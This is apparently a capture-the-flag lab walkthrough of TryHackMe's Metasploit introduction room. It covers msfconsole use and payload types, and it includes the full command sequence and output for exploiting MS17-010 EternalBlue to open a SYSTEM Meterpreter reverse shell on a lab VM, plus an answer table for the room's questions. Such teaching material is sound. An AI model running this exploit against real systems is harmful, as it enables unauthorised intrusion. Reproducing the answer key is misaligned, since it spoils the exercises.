# Metasploit: Introduction

![19 Metasploit: Introduction](../assets/metasploit-introduction.jpg)

- **Room:** https://tryhackme.com/room/rpmetasploit
- **Difficulty:** Easy
- **Type:** Walkthrough — hands-on msfconsole practice on the AttackBox against a lab VM (MS17-010 EternalBlue)
- **Official description:** "An introduction to the main components of the Metasploit Framework."

## Learning objectives

- Understand what the Metasploit Framework is and how it supports every phase of a penetration test, from information gathering to post-exploitation
- Learn the core vocabulary: vulnerability, exploit and payload, and tell singles apart from staged payloads
- Navigate msfconsole: launch it, search for modules, inspect them with `info`, and switch contexts with `use` and `back`
- Configure a module's options with `set`, `setg` and `unset`, then launch it with `exploit` (or `run`) and manage the resulting sessions
- Exploit MS17-010 (EternalBlue) on a lab target and open a Meterpreter session

## Tools used

`msfconsole` (Metasploit Framework 6, on the TryHackMe AttackBox), plus ordinary Linux commands run inside the console (`ls`, `ping`, `clear`, `history`). The room also uses a lab VM as the target.

## Diagrams

### The three steps of exploitation with Metasploit

```mermaid
flowchart LR
    A[Find the exploit\nsearch the module database] --> B[Customise the exploit\nset RHOSTS, RPORT,\nLHOST, LPORT, PAYLOAD]
    B --> C[Exploit the service\nexploit / run]
    C --> D[Session opens\nMeterpreter or shell]
```

*Diagram: Metasploit reduces exploitation to three steps — find the right module, set its options for your target, then launch it and work with the session it opens. Diagram created for this writeup.*

### Singles vs staged payloads

```mermaid
flowchart TB
    subgraph SINGLE[Singles — inline payloads]
        S1[One self-contained payload] --> S2[No second download needed]
        S2 --> S3["Underscore in the name:\nwindows/x64/pingback_reverse_tcp"]
    end
    subgraph STAGED[Staged payloads]
        T1[Small stager uploaded first] --> T2[Stager downloads the stage]
        T2 --> T3["Slash in the name:\nwindows/x64/shell/reverse_tcp"]
    end
```

*Diagram: singles ship everything in one piece and use an underscore in the payload path; staged payloads split into a small stager and a downloaded stage and use a slash between the stage components. The smaller initial size of a staged payload is its main advantage. Diagram created for this writeup.*

### msfconsole contexts — the prompt tells you where you are

```mermaid
flowchart LR
    A["root@ip-...:~#\nregular shell\nno Metasploit commands"] -->|"msfconsole"| B["msf6 >\nconsole prompt\nno module loaded"]
    B -->|"use exploit/..."| C["msf6 exploit(...) >\nmodule context\nset / show options / exploit"]
    C -->|"exploit"| D["meterpreter >\npost-exploitation\nMeterpreter commands"]
    C -->|"back"| B
    D -->|"background / CTRL+Z"| B
```

*Diagram: the prompt always shows your context — a plain shell, the bare msfconsole prompt, a loaded module, or a live Meterpreter session. Settings made with `set` live only in the current module's context; `setg` makes them global. Diagram created for this writeup.*

## Methodology

### 1. Introduction to Metasploit

Metasploit is the most widely used exploitation framework. It supports all phases of a penetration testing engagement, from information gathering to post-exploitation, and it is also useful for vulnerability research and exploit development.

There are two main versions:

| Version | Notes |
|---------|-------|
| Metasploit Pro | Commercial version, automates and manages tasks, has a graphical user interface (GUI) |
| Metasploit Framework | Open-source, command-line version — the focus of this room, pre-installed on the AttackBox and most penetration testing Linux distributions |

The framework's main components are `msfconsole` (the command-line interface), modules (exploits, scanners, payloads and more) and stand-alone tools such as `msfvenom`, `pattern_create` and `pattern_offset`. Start the lab machine and the AttackBox before working through the room — the AttackBox opens in split-screen view.

**Answer — No answer needed: `No answer needed`**

### 2. Main components of Metasploit

Launch the console from the AttackBox terminal:

```bash
msfconsole
```

Modules are small components built to perform one specific task — exploiting a vulnerability, scanning a target, brute-forcing a login. Before the module list, three terms matter:

| Term | Meaning |
|------|---------|
| Vulnerability | A design, coding or logic flaw in the target system; exploiting it can disclose confidential information or allow code execution |
| Exploit | The code that takes advantage of a flaw on the target system |
| Payload | The code that runs on the target system after the exploit succeeds, to achieve the attacker's goal — a shell, a new user, running a command |

The module categories, each a folder under `/opt/metasploit-framework/embedded/framework/modules` on the AttackBox:

| Category | What it holds |
|----------|---------------|
| Auxiliary | Supporting modules — scanners, crawlers, fuzzers |
| Encoders | Encode the exploit and payload so signature-based antivirus may miss them (limited success — AV does more than signature checks) |
| Evasion | Modules that try to evade antivirus, e.g. Windows Defender evasion |
| Exploits | Exploits, organised by target system |
| NOPs | No-operation instructions (`0x90` on x86) used as a buffer to reach consistent payload sizes |
| Payloads | Code that runs on the target — subfolders `adapters`, `singles`, `stagers`, `stages` |
| Post | Post-exploitation modules, run against an existing session |

Payloads deserve a closer look. **Singles** are self-contained: they need no additional component to run (add a user, launch `notepad.exe`). **Staged** payloads first upload a small stager, which sets up a connection channel and downloads the rest of the payload (the stage), keeping the initial size small. Metasploit marks the difference in the path name:

- `generic/shell_reverse_tcp` — inline (single): underscore between `shell` and `reverse`
- `windows/x64/shell/reverse_tcp` — staged: slash between `shell` and `reverse`

So `windows/x64/pingback_reverse_tcp` uses an underscore and is a **single**.

**Answers — name of the code taking advantage of a flaw: `Exploit`; name of the code that runs on the target to achieve the attacker's goal: `Payload`; what self-contained payloads are called: `Singles`; is `windows/x64/pingback_reverse_tcp` singles or staged: `Singles`**

### 3. Msfconsole

Once launched, the prompt changes to `msf6 >` (or `msf5 >` on older versions). The console behaves like a regular shell for most Linux commands — `ls` lists the folder Metasploit was launched from, `ping -c 1 8.8.8.8` sends a single ping — but it does not support output redirection (`help > help.txt` fails with "No such command").

```bash
msf6 > ls
[*] exec: ls
msf6 > ping -c 1 8.8.8.8
[*] exec: ping -c 1 8.8.8.8
PING 8.8.8.8 (8.8.8.8) 56(84) bytes of data.
64 bytes from 8.8.8.8: icmp_seq=1 ttl=109 time=1.33 ms
```

Useful console habits:

- `help` on its own, or `help <command>` for one command's usage — e.g. `help set` shows `set [option] [value]`
- `history` lists commands typed earlier
- Tab completion works — typing `he` and pressing Tab completes to `help`

The console is managed by **context**: settings made in one module's context are lost when you switch modules, unless set globally. Load the EternalBlue exploit as the running example:

```bash
msf6 > use exploit/windows/smb/ms17_010_eternalblue
[*] No payload configured, defaulting to windows/x64/meterpreter/reverse_tcp
msf6 exploit(windows/smb/ms17_010_eternalblue) >
```

EternalBlue (MS17-010) is an SMBv1 kernel pool corruption exploit, allegedly developed by the NSA and leaked by the Shadow Brokers in April 2017; it was exploited worldwide by the WannaCry ransomware in May 2017. The prompt now shows the loaded module, and Linux commands still work inside the context. `show options` prints what the module needs:

```bash
msf6 exploit(windows/smb/ms17_010_eternalblue) > show options

Module options (exploit/windows/smb/ms17_010_eternalblue):
   Name           Current Setting  Required  Description
   ----           ---------------  --------  -----------
   RHOSTS                          yes       The target host(s), range CIDR identifier, or hosts file with syntax 'file:'
   RPORT          445              yes       The target port (TCP)
   SMBDomain      .                no        (Optional) The Windows domain to use for authentication
   SMBPass                         no        (Optional) The password for the specified username
   SMBUser                         no        (Optional) The username to authenticate as
   VERIFY_ARCH    true             yes       Check if remote architecture matches exploit Target.
   VERIFY_TARGET  true             yes       Check if remote OS matches exploit Target.

Payload options (windows/x64/meterpreter/reverse_tcp):
   Name      Current Setting  Required  Description
   ----      ---------------  --------  -----------
   EXITFUNC  thread           yes       Exit technique (Accepted: '', seh, thread, process, none)
   LHOST     10.10.220.191    yes       The listen address (an interface may be specified)
   LPORT     4444             yes       The listen port
```

A post-exploitation module instead asks mainly for a `SESSION` — the ID of an existing connection. `show payloads` lists the payloads compatible with the loaded module, and `show <type>` (e.g. `show auxiliary`) lists modules of that type from any context. Leave a context with `back`:

```bash
msf6 exploit(windows/smb/ms17_010_eternalblue) > back
msf6 >
```

`info` inside a module's context (or `info <module path>` from the main prompt) prints full details — author, rank, disclosure date, references and options. For EternalBlue the providers listed include Sean Dillon, Dylan Davis, Equation Group, Shadow Brokers and thelightcosine.

`search` is the most useful command: it searches the module database by CVE number, exploit name or target system. A plain keyword search finds modules related to Apache:

```bash
msf6 > search apache
```

Search results are numbered, so a module can be loaded by index (`use 0`) as well as by name, and the rank column rates reliability — though a low-ranked exploit can work perfectly and a high-ranked one can crash the target, so rank is a guide, not a guarantee. Filters narrow the search, e.g. `search type:auxiliary telnet` for auxiliary modules only.

The `info` output for a module also names who provided it. The `auxiliary/scanner/ssh/ssh_login` module was provided by **todb**.

**Answers — how would you search for a module related to Apache: `search apache`; who provided the auxiliary/scanner/ssh/ssh_login module: `todb`**

### 4. Working with modules

Once a module is loaded with `use`, set its parameters — always check the prompt first, because five different prompts appear in this workflow:

| Prompt | Meaning |
|--------|---------|
| `root@ip-10-10-XX-XX:~#` | Regular shell — no Metasploit commands |
| `msf6 >` | msfconsole, no context — context-specific commands cannot be used |
| `msf6 exploit(windows/smb/ms17_010_eternalblue) >` | Module context — `set`, `show options`, `exploit` work here |
| `meterpreter >` | A Meterpreter agent is loaded on the target — Meterpreter commands |
| `C:\Windows\system32>` | A shell on the target system — commands run on the target |

Every parameter is set the same way: `set PARAMETER_NAME VALUE`. The ones you will use most:

| Parameter | Meaning |
|-----------|---------|
| RHOSTS | Remote host — target IP, range (CIDR or `10.10.10.x – 10.10.10.y`) or a file of targets (`file:/path/of/targets.txt`) |
| RPORT | Remote port — the port the vulnerable application runs on |
| PAYLOAD | The payload to use with the exploit |
| LHOST | Local host — your AttackBox/Kali IP, where the reverse shell connects back to |
| LPORT | Local port — the port on your machine the reverse shell connects back to |
| SESSION | Session ID, used by post-exploitation modules |

Set the target and check it landed:

```bash
msf6 exploit(windows/smb/ms17_010_eternalblue) > set rhosts 10.10.165.39
rhosts => 10.10.165.39
msf6 exploit(windows/smb/ms17_010_eternalblue) > show options
```

Re-running `set` with a different value overrides it. `unset <parameter>` clears one value, `unset all` flushes the whole datastore. `setg` sets a value globally so it survives switching modules, and `unsetg` clears it — for example, set the target once with `setg` and it is already filled in when you switch to the `auxiliary/scanner/smb/smb_ms17_010` scanner:

```bash
msf6 exploit(windows/smb/ms17_010_eternalblue) > setg rhosts 10.10.165.39
msf6 exploit(windows/smb/ms17_010_eternalblue) > back
msf6 > use auxiliary/scanner/smb/smb_ms17_010
msf6 auxiliary(scanner/smb/smb_ms17_010) > show options
# RHOSTS is already 10.10.165.39
```

With all parameters set, launch the module with `exploit` — `run` is an alias, created because "exploit" sounds wrong for a scanner. `exploit -z` runs the exploit and backgrounds the session as soon as it opens, so you stay at the msfconsole prompt:

```bash
msf6 exploit(windows/smb/ms17_010_eternalblue) > exploit -z
[*] Started reverse TCP handler on 10.10.44.70:4444
[*] 10.10.12.229:445 - Using auxiliary/scanner/smb/smb_ms17_010 as check
[+] 10.10.12.229:445      - Host is likely VULNERABLE to MS17-010! - Windows 7 Professional 7601 Service Pack 1 x64 (64-bit)
[+] 10.10.12.229:445 - ETERNALBLUE overwrite completed successfully (0xC000000D)!
[*] Sending stage (201283 bytes) to 10.10.12.229
[*] Meterpreter session 2 opened (10.10.44.70:4444 -> 10.10.12.229:49186)
[*] Session 2 created in the background.
msf6 exploit(windows/smb/ms17_010_eternalblue) >
```

Some modules also support `check`, which tests whether the target is vulnerable without exploiting it.

A successful exploit creates a **session** — the communication channel between Metasploit and the target. From a Meterpreter prompt, `background` (or `CTRL+Z`) returns to msfconsole without closing the session:

```bash
meterpreter > background
[*] Backgrounding session 2...
msf6 exploit(windows/smb/ms17_010_eternalblue) >
```

`sessions` lists the active ones, and `sessions -i <id>` interacts with a specific session:

```bash
msf6 > sessions
Active sessions
===============
  Id  Name  Type                     Information                   Connection
  --  ----  ----                     -----------                   ----------
  1         meterpreter x64/windows  NT AUTHORITY\SYSTEM @ JON-PC  10.10.44.70:4444 -> 10.10.12.229:49163 (10.10.12.229)
  2         meterpreter x64/windows  NT AUTHORITY\SYSTEM @ JON-PC  10.10.44.70:4444 -> 10.10.12.229:49186 (10.10.12.229)

msf6 > sessions -i 2
[*] Starting interaction with 2...
meterpreter >
```

**Answers — how would you set the LPORT value to 6666: `set LPORT 6666`; how would you set the global value for RHOSTS to 10.10.19.23: `setg RHOSTS 10.10.19.23`; what command would you use to clear a set payload: `unset PAYLOAD`; what command do you use to proceed with the exploitation phase: `exploit`**

### 5. Summary

Metasploit makes exploitation a three-step process: find the exploit, customise it for the target, and exploit the vulnerable service — with a module available for each step. This room covered the framework's components, msfconsole navigation, module configuration and session handling, and used the MS17-010 EternalBlue exploit to gain access to the target VM. Later rooms in the module go deeper into Metasploit's components.

**Answer — No answer needed: `No answer needed`**

## All Questions & Answers

| # | Question | Answer |
|---|----------|--------|
| 1 | No answer needed | `No answer needed` |
| 2 | What is the name of the code taking advantage of a flaw on the target system? | `Exploit` |
| 3 | What is the name of the code that runs on the target system to achieve the attacker's goal? | `Payload` |
| 4 | What are self-contained payloads called? | `Singles` |
| 5 | Is "windows/x64/pingback_reverse_tcp" among singles or staged payload? | `Singles` |
| 6 | How would you search for a module related to Apache? | `search apache` |
| 7 | Who provided the auxiliary/scanner/ssh/ssh_login module? | `todb` |
| 8 | How would you set the LPORT value to 6666? | `set LPORT 6666` |
| 9 | How would you set the global value for RHOSTS to 10.10.19.23? | `setg RHOSTS 10.10.19.23` |
| 10 | What command would you use to clear a set payload? | `unset PAYLOAD` |
| 11 | What command do you use to proceed with the exploitation phase? | `exploit` |
| 12 | No answer needed. | `No answer needed` |

Note on question 6: the room's own text shows plain keyword searches such as `search ms17-010`, and the walkthroughs consulted for this room agree the expected answer is `search apache`. Do not confuse this with the newer, separate room "Metasploit: The Basics", which asks the same idea with a type filter (`search type:exploit apache`).

Note on question 5: `pingback_reverse_tcp` joins its components with an underscore, which the room defines as the marker of a single (inline) payload — a slash would mark it staged.

## Key takeaways

- Metasploit's workflow is always the same three steps: find the module with `search`, customise it with `set`, launch it with `exploit` — and every step happens inside msfconsole.
- The prompt is your compass: `msf6 >`, a module context, `meterpreter >` and a target shell each accept different commands, so check the prompt before typing.
- `set` is local to the current module's context, `setg` is global across modules, and `unset` / `unset all` / `unsetg` clear them — use `show options` to confirm a value actually landed.
- Singles are self-contained (underscore in the path); staged payloads split into stager plus stage (slash in the path) and stay small up front.
- Exploit rank is only a reliability hint: a low-ranked exploit can work and a high-ranked one can crash the target, so treat the lab target as fragile and verify with `check` where the module supports it.
- MS17-010 EternalBlue is the canonical example here — a leaked SMBv1 exploit behind WannaCry — and it shows why keeping services patched matters more than any single tool.

## Sources

- Official room: https://tryhackme.com/room/rpmetasploit
